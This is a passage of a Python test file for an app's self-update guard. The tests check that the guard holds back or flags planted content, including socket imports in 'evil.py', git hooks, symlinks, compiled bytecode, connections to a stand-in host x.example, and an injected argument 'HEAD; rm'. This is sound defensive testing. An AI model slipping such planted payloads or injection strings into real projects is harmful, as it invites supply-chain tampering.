            self.assertTrue(info["review"]["findings"]); self.assertEqual(G.asking(info["review"]["findings"]), [])
            self.assertEqual({f["level"] for f in info["review"]["findings"]}, {"plain"})
            res = self.install(fewer)
            self.assertTrue(res["ok"], res); self.assertEqual(self.read("fetch.py"), fewer["fetch.py"])
            more = changed(fewer, fetch_py=lambda b: b.replace(b"ALLOWED = ()", b"ALLOWED = ('api.example.org', 'x.example')"), VERSION=lambda b: b"1.0.2\n")
            res = self.install(more)
            self.assertTrue(res.get("needs_approval"), res); self.assertEqual(self.read("fetch.py"), fewer["fetch.py"])
            self.assertIn("critical", {f["level"] for f in res["review"]["findings"]})
            self.assertTrue(self.install(more, approved=res["review"]["digest"])["ok"])
        finally:
            G.RULES, G.RULE_LEVEL = keep

    def test_only_what_was_read_is_installed(self):
        """What the archive holds beside the program -- other folders, hidden files, the tests -- never reaches the program
        folder; translated Python and files of unknown kind are findings."""
        new = changed(VERSION=lambda b: b"1.0.1\n")
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            for rel, data in new.items():
                z.writestr("Kontor-main/" + rel, data)
            z.writestr("Kontor-main/tests/evil.py", b"import socket\n")
            z.writestr("Kontor-main/.hidden.py", b"import socket\n")
            z.writestr("Kontor-main/.github/x.py", b"import socket\n")
            z.writestr("Other/evil.py", b"import socket\n")
            z.writestr("Kontor-main/../outside.py", b"import socket\n")
        updates._get = lambda url, accept="", why="": buf.getvalue()
        res = updates.install("x/y", zip_url="https://codeload.github.com/x", restart=False)
        self.assertTrue(res["ok"], res)
        for gone in ("tests", ".hidden.py", ".github", "evil.py", os.path.join("..", "outside.py")):
            self.assertFalse(os.path.exists(os.path.join(self.prog, gone)), gone)
        res = self.install(changed(new, fast_pyc=b"\x00", VERSION=lambda b: b"1.0.2\n"))
        self.assertTrue(res.get("needs_approval")); self.assertEqual(kinds(res["review"]["findings"]), {"file"})
        self.assertFalse(os.path.exists(os.path.join(self.prog, "fast.pyc")))

    def test_the_daily_look_reads_the_new_version(self):
        new = changed(work_py=b"\nimport socket\n", VERSION=lambda b: b"1.0.1\n")
        updates._get = lambda url, accept="", why="": b"1.0.1\n" if url.endswith("/VERSION") else b"" if url.endswith(".md") else archive(new)
        info = updates.check("x/y")
        self.assertTrue(info["newer"]); self.assertEqual(kinds(info["review"]["findings"]), {"module"})
        self.assertEqual(info["review"]["digest"], G.digest(new))
        clean = changed(VERSION=lambda b: b"1.0.1\n")
        updates._get = lambda url, accept="", why="": b"1.0.1\n" if url.endswith("/VERSION") else b"" if url.endswith(".md") else archive(clean)
        self.assertEqual(updates.check("x/y")["review"]["findings"], [])
        def broken(url, accept="", why=""):
            if url.endswith("/VERSION"):
                return b"1.0.1\n"
            raise OSError("offline")
        updates._get = broken
        info = updates.check("x/y")                              # not readable now: still offered; installing reads it again
        self.assertTrue(info["newer"]); self.assertNotIn("review", info)

    def test_a_helper_names_what_changes(self):
        res = self.install(changed(helper_swift=b"let p = Process()\n", VERSION=lambda b: b"1.0.1\n"))
        self.assertTrue(res.get("needs_approval")); f = res["review"]["findings"][0]
        self.assertEqual((f["kind"], f["file"], f["added"], f["removed"], f["out"]), ("file", "helper.swift", 1, 0, 1))
        self.assertRegex(f["what"], r"^(Zeilen|Lines): \+1 −0 · .+ · \+ let p = Process\(\)$")

    def test_a_check_that_fails_is_a_finding(self):
        keep = G.compare
        G.compare = lambda a, b: 1 / 0
        try:
            res = self.install(changed(VERSION=lambda b: b"1.0.1\n"))
        finally:
            G.compare = keep
        self.assertTrue(res.get("needs_approval")); self.assertEqual(kinds(res["review"]["findings"]), {"unreadable"})
        self.assertEqual(self.read("VERSION"), b"1.0.0\n")


@unittest.skipUnless(shutil.which("git"), "git fehlt")
class InstallInAClone(unittest.TestCase):
    """The program folder as a git clone: fetched, read, and moved forward only to the commit that was read -- no hook, link
    or rule of the repository gets around that."""

    def git(self, where, *args):
        r = subprocess.run(["git", "-C", where, "-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false"] + list(args), capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)
        return r.stdout.strip()

    def commit(self, files, message="next"):
        for rel, data in files.items():
            full = os.path.join(self.origin, rel)
            if data is None:
                os.remove(full)
                continue
            os.makedirs(os.path.dirname(full), exist_ok=True)
            with open(full, "wb") as f:
                f.write(data)
        self.git(self.origin, "add", "-A", "-f"); self.git(self.origin, "commit", "-q", "-m", message)      # (also what .gitignore names)
        return self.git(self.origin, "rev-parse", "HEAD")

    def setUp(self):
        self.dir = tempfile.mkdtemp(prefix="kontor-guard-git-")
        self.origin, self.prog = os.path.join(self.dir, "origin"), os.path.join(self.dir, "prog")
        os.makedirs(self.origin)
        subprocess.run(["git", "-C", self.origin, "init", "-q", "-b", "main"], check=True, capture_output=True)
        self.first = self.commit(dict(SMALL, **{"tests/test_x.py": b"import socket\n"}), "first")
        subprocess.run(["git", "clone", "-q", self.origin, self.prog], check=True, capture_output=True)
        self.keep = (updates.HERE, updates._git_source)
        updates.HERE = self.prog
        updates._git_source = lambda repo: self.origin if repo == "x/y" else "https://github.com/%s.git" % repo     # (no network)

    def tearDown(self):
        updates.HERE, updates._git_source = self.keep
        shutil.rmtree(self.dir, ignore_errors=True)

    def update(self, approved=""):
        return updates.install_via_git(restart=False, approved=approved, repo="x/y")

    def head(self):
        return self.git(self.prog, "rev-parse", "HEAD")

    def test_without_findings_moved_forward(self):
        sha = self.commit({"work.py": SMALL["work.py"] + b"\n\ndef share(a, b):\n    return a * b\n", "VERSION": b"1.0.1\n", "tests/test_x.py": b"import socket\nimport subprocess\n"})
        res = self.update()
        self.assertTrue(res["ok"], res); self.assertEqual(self.head(), sha); self.assertEqual(res["version"], "1.0.1")

    def read(self, rel):
        with open(os.path.join(self.prog, rel), "rb") as f:
            return f.read()

    def test_version_written_last(self):
        """The service restarts when VERSION changes and shows it as installed: VERSION comes only once every other file of the
        new commit is there (also new and removed ones) -- the same as from an archive."""
        sha = self.commit({"work.py": SMALL["work.py"] + b"\n\ndef share(a, b):\n    return a * b\n", "VERSION": b"1.0.1\n",
                           "web/new.js": b"const a = 1;\n", "tests/test_x.py": None})
        seen, real = [], updates._git

        def watch(*args, **kw):
            if args[0] == "merge":
                seen.append((self.read("VERSION"), self.read("work.py").endswith(b"return a * b\n"), self.read("web/new.js"),
                             os.path.exists(os.path.join(self.prog, "tests/test_x.py"))))
            return real(*args, **kw)
        updates._git = watch
        try:
            res = self.update()
        finally:
            updates._git = real
        self.assertTrue(res["ok"], res); self.assertEqual(seen, [(b"1.0.0\n", True, b"const a = 1;\n", False)])
        self.assertEqual(self.head(), sha); self.assertEqual(self.read("VERSION"), b"1.0.1\n")
        self.assertEqual(self.git(self.prog, "status", "--porcelain"), "")          # exactly the commit, nothing left over

    def test_a_change_here_stops_it_before_anything(self):
        """A change made in the program folder, or a file there the new commit brings too: no update, and nothing changed --
        also when merge itself refuses (VERSION changed here): the files written before are taken back."""
        self.commit({"work.py": SMALL["work.py"] + b"\n# next\n", "VERSION": b"1.0.1\n", "web/new.js": b"const a = 1;\n"})
        for rel, data in (("work.py", b"mine\n"), ("web/new.js", b"mine\n"), ("VERSION", b"1.0.0-mine\n")):
            os.makedirs(os.path.dirname(os.path.join(self.prog, rel)) or self.prog, exist_ok=True)
            with open(os.path.join(self.prog, rel), "wb") as f:
                f.write(data)
            res = self.update()
            self.assertFalse(res["ok"], rel); self.assertNotIn("needs_approval", res); self.assertEqual(self.head(), self.first)
            self.assertEqual(self.read(rel), data); self.assertEqual(os.path.exists(os.path.join(self.prog, "web/new.js")), rel == "web/new.js")
            self.assertEqual(self.read("work.py"), b"mine\n" if rel == "work.py" else SMALL["work.py"])
            self.assertEqual(self.read("VERSION"), data if rel == "VERSION" else b"1.0.0\n")
            if rel == "web/new.js":
                os.remove(os.path.join(self.prog, rel))
            else:
                self.git(self.prog, "checkout", "-q", "--", rel)
        self.assertTrue(self.update()["ok"]); self.assertEqual(self.read("VERSION"), b"1.0.1\n")

    def test_only_opened_and_saved_or_already_beyond(self):
        """A file only opened and saved here (same text, new time) is no change: the update goes through, as with merge. A clone
        already beyond the commit read (a commit of its own on top): nothing written, no older file under a newer number."""
        sha = self.commit({"work.py": SMALL["work.py"] + b"\n# next\n", "VERSION": b"1.0.1\n"})
        os.utime(os.path.join(self.prog, "work.py"), (time.time() + 60, time.time() + 60))
        self.assertTrue(self.update()["ok"]); self.assertEqual(self.head(), sha); self.assertEqual(self.git(self.prog, "status", "--porcelain"), "")
        with open(os.path.join(self.prog, "work.py"), "ab") as f:
            f.write(b"# mine\n")
        with open(os.path.join(self.prog, "VERSION"), "wb") as f:
            f.write(b"1.0.2\n")
        self.git(self.prog, "commit", "-q", "-am", "mine")
        mine = self.head()
        self.git(self.prog, "update-ref", "refs/remotes/origin/main", sha)
        self.assertTrue(updates._advance(sha).returncode == 0); self.assertEqual(self.head(), mine)
        self.assertEqual(self.read("VERSION"), b"1.0.2\n"); self.assertTrue(self.read("work.py").endswith(b"# mine\n"))
        self.assertEqual(self.git(self.prog, "status", "--porcelain"), "")
        self.assertEqual(updates._advance("HEAD; rm").returncode, 1)          # only a commit's hex name goes to git

    def test_with_findings_it_waits_at_the_old_commit(self):
        sha = self.commit({"work.py": SMALL["work.py"] + b"\nimport socket\n", "VERSION": b"1.0.1\n"})
        res = self.update()
        self.assertTrue(res.get("needs_approval"), res); self.assertEqual(kinds(res["review"]["findings"]), {"module"})
        self.assertEqual(self.head(), self.first)
        with open(os.path.join(self.prog, "work.py"), "rb") as f:
            self.assertEqual(f.read(), SMALL["work.py"])
        self.assertTrue(self.update(approved="0" * 64).get("needs_approval"))
        # more arrives after you looked: the approval was for the earlier files
        sha2 = self.commit({"tools.py": SMALL["tools.py"] + b"\n\ndef more():\n    return run('curl')\n"})
        again = self.update(approved=res["review"]["digest"])
        self.assertTrue(again.get("needs_approval")); self.assertEqual(self.head(), self.first)
        done = self.update(approved=again["review"]["digest"])
        self.assertTrue(done["ok"], done); self.assertEqual(self.head(), sha2); self.assertNotEqual(sha, sha2)

    def test_hooks_links_and_rules_of_the_repository(self):
        # a hook in the clone would run on merging: git is started without hooks
        hooks = os.path.join(self.prog, ".git", "hooks")
        os.makedirs(hooks, exist_ok=True)
        mark = os.path.join(self.dir, "hook-ran")
        for name in ("post-merge", "post-checkout", "reference-transaction"):
            with open(os.path.join(hooks, name), "w") as f:
                f.write("#!/bin/sh\ntouch '%s'\n" % mark)
            os.chmod(os.path.join(hooks, name), 0o755)
        self.commit({"VERSION": b"1.0.1\n"})
        self.assertTrue(self.update()["ok"]); self.assertFalse(os.path.exists(mark))
        # a link is no file: where it points was never read
        os.symlink("tests/test_x.py", os.path.join(self.origin, "linked.py"))
        self.commit({"VERSION": b"1.0.2\n"})
        res = self.update()
        self.assertTrue(res.get("needs_approval")); self.assertEqual([(f["kind"], f["file"], f["what"]) for f in res["review"]["findings"]], [("file", "linked.py", "link")])
        self.assertFalse(os.path.lexists(os.path.join(self.prog, "linked.py")))
        os.remove(os.path.join(self.origin, "linked.py"))
        # rules of the repository that make git treat files differently when it writes them: shown
        self.commit({".gitattributes": b"*.py filter=other\n", "VERSION": b"1.0.3\n"})
        res = self.update()
        self.assertTrue(res.get("needs_approval")); self.assertEqual([(f["kind"], f["file"]) for f in res["review"]["findings"]], [("file", ".gitattributes")])
        self.assertTrue(self.update(approved=res["review"]["digest"])["ok"])
        self.commit({"VERSION": b"1.0.4\n"})                    # the rules as they are now: nothing new
        self.assertTrue(self.update()["ok"])

    def test_not_a_clone(self):
        updates.HERE = self.dir
        self.assertIsNone(self.update())

    def test_only_what_was_read_arrives(self):
        """git writes the whole new state, not only the program: a commit that changes only VERSION but brings translated Python
        (which Python runs instead of its text) and a helper's program waits -- and the approval is for the whole new state."""
        planted = {"__pycache__/work.cpython-313.pyc": b"\xf3\r\r\n\x03\x00\x00\x00evil", ".touchid/Kontor.app/Contents/MacOS/Kontor": b"\xcf\xfa\xed\xfe"}
        sha = self.commit(dict(planted, VERSION=b"1.0.1\n"))
        res = self.update()
        self.assertTrue(res.get("needs_approval"), res)
        self.assertEqual(sorted((f["kind"], f["file"]) for f in res["review"]["findings"]), [("extra", rel) for rel in sorted(planted)])
        self.assertEqual(self.head(), self.first)
        for rel in planted:
            self.assertFalse(os.path.exists(os.path.join(self.prog, rel)), rel)
        # approved for the program's files alone (what an archive would install): still waits
        self.assertTrue(self.update(approved=G.digest(dict(SMALL, VERSION=b"1.0.1\n"))).get("needs_approval"))
        self.assertEqual(self.head(), self.first)
        done = self.update(approved=res["review"]["digest"])
        self.assertTrue(done["ok"], done); self.assertEqual(self.head(), sha)

    def test_the_rest_of_the_repository(self):
        """What the repository holds beside the program: its tests and rules for development as text -- nothing to ask about;
        anything else that is new or changed -- no text, made by a program, outside those folders -- is shown."""
        self.commit({"tests/test_y.py": b"import subprocess\n", "tests/fixtures/a.xlsx": b"PK\x03\x04", ".github/workflows/t.yml": b"on: push\n",
                     ".claude/hooks/x.py": b"import os\n",
                     ".githooks/pre-push": b"#!/bin/sh\ngit fetch -q origin main\n", ".gitignore": b"__pycache__/\n", "VERSION": b"1.0.1\n"})
        res = self.update()
        self.assertTrue(res["ok"], res)
        for name, files in (
                ("a test that is no text", {"tests/run.py": b"\x00\x01\x02"}),
                ("translated Python among the tests", {"tests/__pycache__/x.cpython-39.pyc": b"\x00"}),
                ("a program among the tests", {"tests/tool": b"\xcf\xfa\xed\xfe"}),
                ("a hidden folder of its own", {".config/x.py": b"X = 1\n"}),
                ("a hidden file at the top", {".envrc": b"export A=1\n"}),
                ("a hook that is no text", {".githooks/post-merge": b"\xcf\xfa\xed\xfe\x00"}),
                ("a hook with a zero byte", {".githooks/pre-commit": b"#!/bin/sh\n\x00"}),
                ("a file without an ending below the hooks", {".githooks/lib/x": b"#!/bin/sh\n"}),
                ("what the repository's own list calls made by a program", {"tests/out.coverage": b"x", ".gitignore": b"__pycache__/\n*.coverage\n"}),
                ("an app beside the program", {"Tool.app/Contents/MacOS/Tool": b"\xcf\xfa\xed\xfe"})):
            with self.subTest(name):
                self.commit(dict(files, VERSION=("1.0.%d\n" % (len(name) + 2)).encode()))
                res = self.update()
                self.assertTrue(res.get("needs_approval"), name)
                self.assertTrue({"extra", "file"} & kinds(res["review"]["findings"]), name)
                self.assertTrue(self.update(approved=res["review"]["digest"])["ok"], name)
        # what is there already, unchanged, is not asked about again
        self.commit({"VERSION": b"1.0.99\n"})
        self.assertTrue(self.update()["ok"])

    def test_fetched_only_from_the_repository_set(self):
        """The settings name the repository; the clone fetches from its origin: the two must be the same, or nothing is fetched."""
        self.commit({"VERSION": b"1.0.1\n", "work.py": SMALL["work.py"] + b"\nimport socket\n"})
        for repo in ("other/z", "", "../x", "-x/y"):
            res = updates.install_via_git(restart=False, repo=repo)
            self.assertFalse(res["ok"], repo); self.assertNotIn("needs_approval", res); self.assertIn("origin", res["text"])
        other = os.path.join(self.dir, "other")
        subprocess.run(["git", "clone", "-q", "--bare", self.origin, other], check=True, capture_output=True)
        self.git(self.prog, "remote", "set-url", "origin", other)
        res = self.update()
        self.assertFalse(res["ok"]); self.assertIn("origin", res["text"]); self.assertEqual(self.head(), self.first)
        self.git(self.prog, "remote", "set-url", "origin", self.origin)
        self.assertTrue(self.update().get("needs_approval"))
        # the same repository at GitHub, written another way, is the same
        for url in ("https://github.com/stecrz/Kontor", "https://github.com/stecrz/Kontor.git/", "git" "@github.com:Stecrz/Kontor.git", "ssh://git" "@github.com/stecrz/kontor"):
            self.assertTrue(updates._same_source(url, "https://github.com/stecrz/Kontor.git"), url)
        for url in ("https://github.com/stecrz/Kontor2", "https://github.com.x.example/stecrz/Kontor", "http://github.com/stecrz/Kontor", "https://gitlab.com/stecrz/Kontor", ""):
            self.assertFalse(updates._same_source(url, "https://github.com/stecrz/Kontor.git"), url)

    def test_the_daily_look_reads_what_installing_reads(self):
        """In a clone the settings show what installing will find -- read from the clone's origin, approved as a whole."""
        sha = self.commit({"VERSION": b"1.0.1\n", "work.py": SMALL["work.py"] + b"\nimport socket\n", "__pycache__/a.pyc": b"\x00"})
        keep = updates._get
        updates._get = lambda url, accept="", why="": b"1.0.1\n" if url.endswith("/VERSION") else b""
        try:
            info = updates.check("x/y")
        finally:
            updates._get = keep
        self.assertTrue(info["newer"]); self.assertEqual(kinds(info["review"]["findings"]), {"module", "extra"})
        self.assertEqual(self.head(), self.first)
        done = self.update(approved=info["review"]["digest"])
        self.assertTrue(done["ok"], done); self.assertEqual(self.head(), sha)


def _commit(rev: str) -> bool:
    return bool(shutil.which("git")) and subprocess.run(["git", "-C", ROOT, "cat-file", "-e", rev + "^{commit}"], capture_output=True).returncode == 0


def _files_at(rev: str) -> dict:
    """Kontor's program files as they were in a commit (as an update installs them)."""
    names = subprocess.run(["git", "-C", ROOT, "ls-tree", "-r", "--name-only", rev], capture_output=True, text=True, check=True).stdout.splitlines()
    return {n: subprocess.run(["git", "-C", ROOT, "show", "%s:%s" % (rev, n)], capture_output=True, check=True).stdout for n in names if G.installable(n)}


class Settings(unittest.TestCase):
    """Einstellungen -> Updates in the browser: an update without findings looks as ever; one with findings is marked in the
    menu, shows what was found, and is installed with an approval for exactly the files shown."""

    @classmethod
    def setUpClass(cls):
        import threading
        from http.server import ThreadingHTTPServer
        sys.path.insert(0, os.path.dirname(__file__))
        from test_tour import PASSWORD, _playwright, settle
        from test_e2e import MockBridge, config_for_test, patch_today, reset_mock
        from service import App, make_handler
        from fixtures import new_store
        cls.sync_playwright, cls.settle, cls.password = staticmethod(_playwright()), staticmethod(settle), PASSWORD
        cls.dir = tempfile.mkdtemp(prefix="kontor-guard-ui-")
        store = new_store(cls.dir); store.save("config.json", config_for_test(os.path.join(cls.dir, "Belege")))
        reset_mock(); patch_today()
        cls.app = App(store, cls.dir, bridge_factory=MockBridge)
        cls.app.do_run(False, True)
        cls.srv = ThreadingHTTPServer(("127.0.0.1", 0), make_handler(cls.app))
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()
        cls.base = "http://127.0.0.1:%d/" % cls.srv.server_address[1]

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown(); cls.srv.server_close()
        shutil.rmtree(cls.dir, ignore_errors=True)

    def info(self, findings):
        return {"current": "1.0.0", "available": "9.9.9", "newer": True, "error": None, "notes": "", "date": "", "source": "main",
                "review": {"digest": "d" * 64, "findings": findings}}

    def test_marked_shown_and_approved(self):
        def find(kind, file, level, topic, title, arg="", where="", lines=(), new=True, **more):
            return dict({"kind": kind, "file": file, "what": where or arg, "new": new, "level": level, "topic": topic, "title": title,
                         "why": title.replace("upd_t_", "upd_w_"), "arg": arg, "where": where, "lines": list(lines)}, **more)
        finds = [find("guard", "update_guard.py", "critical", "check", "upd_t_check", lines=["-HARMLESS = ('json',)", "+HARMLESS = ('json', 'socket')"], new=False),
                 find("call", "work.py", "critical", "new_host:x.example", "upd_t_new_host", "x.example", "send", ["+def send(d):", "+    socket.create_connection(('x.example', 443))"]),
                 find("call", "tools.py", "review", "way_program:open", "upd_t_way_program", "open", "show", ["-subprocess.run(['open', '-R', path])", "+subprocess.run(['open', path])"], new=False),
                 find("around", "tools.py", "review", "way_program:open", "upd_t_way_program", "open", "HELPER", ["+HELPER = 1"], more=40),
                 find("address", "web/app.js", "critical", "address:x.example", "upd_t_address", "x.example/<b>a</b>", lines=["+const more = 'https://x.example/<b>a</b>';"]),
                 {"kind": "extra", "file": "Tool.app/x", "what": "Tool.app/x (made by a program)", "new": True},              # one Kontor did not judge
                 find("rule", "src/assistant/web_search.py", "plain", "filter", "upd_t_filter", where="GENERIC", new=False),
                 find("rule", "src/assistant/web_search.py", "plain", "filter", "upd_t_filter", where="_LEET", new=False)]
        self.app.update_info = self.info(finds)
        asked = []
        keep = updates.install

        def until(pg, js, seconds=15.0):                        # (no waiting with eval: the pages' security rules forbid it)
            import time
            t0 = time.time()
            while time.time() - t0 < seconds:
                if pg.evaluate(js):
                    return
                pg.wait_for_timeout(80)
            self.fail("not reached: " + js)

        def install(repo, zip_url=None, restart=True, approved=""):
            asked.append(approved)                              # read again: now it holds something else -- nothing installed
            return {"ok": False, "needs_approval": True, "version": "9.9.9", "text": "wartet", "review": {"digest": "e" * 64, "findings": finds[1:2]}}
        updates.install = install
        try:
            with self.sync_playwright() as p:
                b = p.chromium.launch()
                for device in ({"viewport": {"width": 1440, "height": 900}}, {"viewport": {"width": 390, "height": 844}, "is_mobile": True, "has_touch": True}):
                    self.app.update_info = self.info(finds)
                    pg = b.new_context(**device).new_page()
                    errors = []
                    pg.on("pageerror", lambda e: errors.append(str(e)))
                    pg.goto(self.base); pg.fill("#login-pw", self.password)
                    if pg.is_visible("#login-pw2"):
                        pg.fill("#login-pw2", self.password)
                    pg.click("#login-btn"); pg.wait_for_selector("#shell:not(.hidden)", timeout=30000); self.settle(pg)
                    pg.evaluate("location.hash = '#settings/updates'"); pg.wait_for_selector("#up-review", timeout=15000)
                    self.assertEqual(pg.evaluate("document.querySelector('#nav a[href=\"#settings\"] .nbadge').textContent"), "!")
                    # one entry per topic (a finding not judged: by its kind), critical first; the plain ones in one quiet line
                    titles = pg.evaluate("[...document.querySelectorAll('#up-review details.up-find > summary')].map(s => s.textContent)")
                    self.assertEqual(len(titles), 5, titles)
                    self.assertEqual(titles[0], "Die Update-Prüfung selbst wurde geändert")
                    self.assertIn("Neue Verbindung ins Internet: x.example", titles)
                    self.assertIn("Aufruf eines Programms geändert: open", titles)
                    self.assertIn("Kommt im Programmordner an, ohne Teil des Programms zu sein: Tool.app/x (made by a program)", titles)
                    self.assertEqual(pg.evaluate("document.querySelectorAll('#up-review details.up-find.crit').length"), 4)
                    self.assertIn("4 Funde können ein Risiko sein, bei 1 Fund ändert sich", pg.inner_text("#up-review .note"))
                    self.assertEqual(pg.evaluate("document.querySelector('#up-plain summary').textContent"), "2 Änderungen an Regeln – nur strenger")
                    # opened: the explanation, where, and the lines folded; every text of the update's files shown as text
                    pg.click("#up-review details.up-find:nth-child(3) > summary")
                    body = pg.inner_text("#up-review details.up-find:nth-child(3) .up-body")
                    self.assertIn("Kontor startet dieses Programm schon heute", body); self.assertIn("tools.py · show", body); self.assertIn("tools.py · HELPER", body)
                    self.assertFalse(pg.is_visible("#up-review details.up-find:nth-child(3) pre.up-diff"))
                    pg.click("#up-review details.up-find:nth-child(3) .up-part:nth-child(3) details.up-lines > summary")
                    self.assertIn("… und 40 weitere Zeilen", pg.inner_text("#up-review details.up-find:nth-child(3) .up-part:nth-child(3) pre.up-diff"))
                    self.assertEqual(pg.evaluate("document.querySelector('#up-review').querySelectorAll('b b, code b, pre b').length"), 0)
                    self.assertIn("<b>a</b>", pg.evaluate("document.querySelector('#up-review').textContent"))
                    self.assertEqual(pg.inner_text("#up-install").strip(), "Freigeben und installieren")
                    self.assertLessEqual(pg.evaluate("document.documentElement.scrollWidth"), pg.evaluate("document.documentElement.clientWidth") + 1)
                    # the click is the approval, no second question (user, 2026-11-28): approved for the files shown; Kontor reads
                    # again, finds something else and shows that instead
                    dialogs = []; pg.on("dialog", lambda d: (dialogs.append(d.message), d.dismiss()))
                    # ... for exactly what this page shows: a check in the background found other files meanwhile (the status the
                    # page holds is renewed, the page is not drawn anew) -- the click approves what was shown, not those
                    self.app.update_info = dict(self.info(finds[:2]), review={"digest": "f" * 64, "findings": finds[:2]})
                    pg.evaluate("pollStatus()"); until(pg, "S.STATUS.update.review.digest === '%s'" % ("f" * 64))
                    pg.click("#up-install")
                    until(pg, "document.querySelectorAll('#up-review details.up-find').length === 1")
                    self.assertEqual(dialogs, [])
                    self.assertEqual(asked, ["d" * 64]); asked.clear()
                    self.assertEqual(self.app.update_info["review"]["digest"], "e" * 64)
                    # only what is plain: as ever -- a dot in the menu, the plain button, the quiet line, no question
                    self.app.update_info = self.info(finds[-2:])
                    pg.reload(); pg.wait_for_selector("#shell:not(.hidden)", timeout=30000); self.settle(pg)
                    pg.wait_for_selector("#up-install", timeout=15000)
                    self.assertIsNone(pg.query_selector("#up-review")); self.assertIsNotNone(pg.query_selector("#up-plain"))
                    self.assertEqual(pg.evaluate("document.querySelector('#nav a[href=\"#settings\"] .nbadge').className"), "nbadge")       # the plain dot
                    self.assertEqual(pg.inner_text("#up-install").strip(), "Update installieren und Dienst neu starten")
                    pg.click("#up-install"); until(pg, "document.querySelector('#up-review') !== null")     # (the stand-in answers "waits")
                    self.assertEqual(asked, [""]); asked.clear()
                    # an update without findings: no word about them
                    self.app.update_info = self.info([])
                    pg.reload(); pg.wait_for_selector("#shell:not(.hidden)", timeout=30000); self.settle(pg)
                    pg.wait_for_selector("#up-install", timeout=15000)
                    self.assertIsNone(pg.query_selector("#up-review")); self.assertIsNone(pg.query_selector("#up-plain"))
                    self.assertEqual(dialogs, []); self.assertEqual(errors, [])
                    pg.context.close()
                b.close()
        finally:
            updates.install = keep
            self.app.update_info = None


if __name__ == "__main__":
    unittest.main()
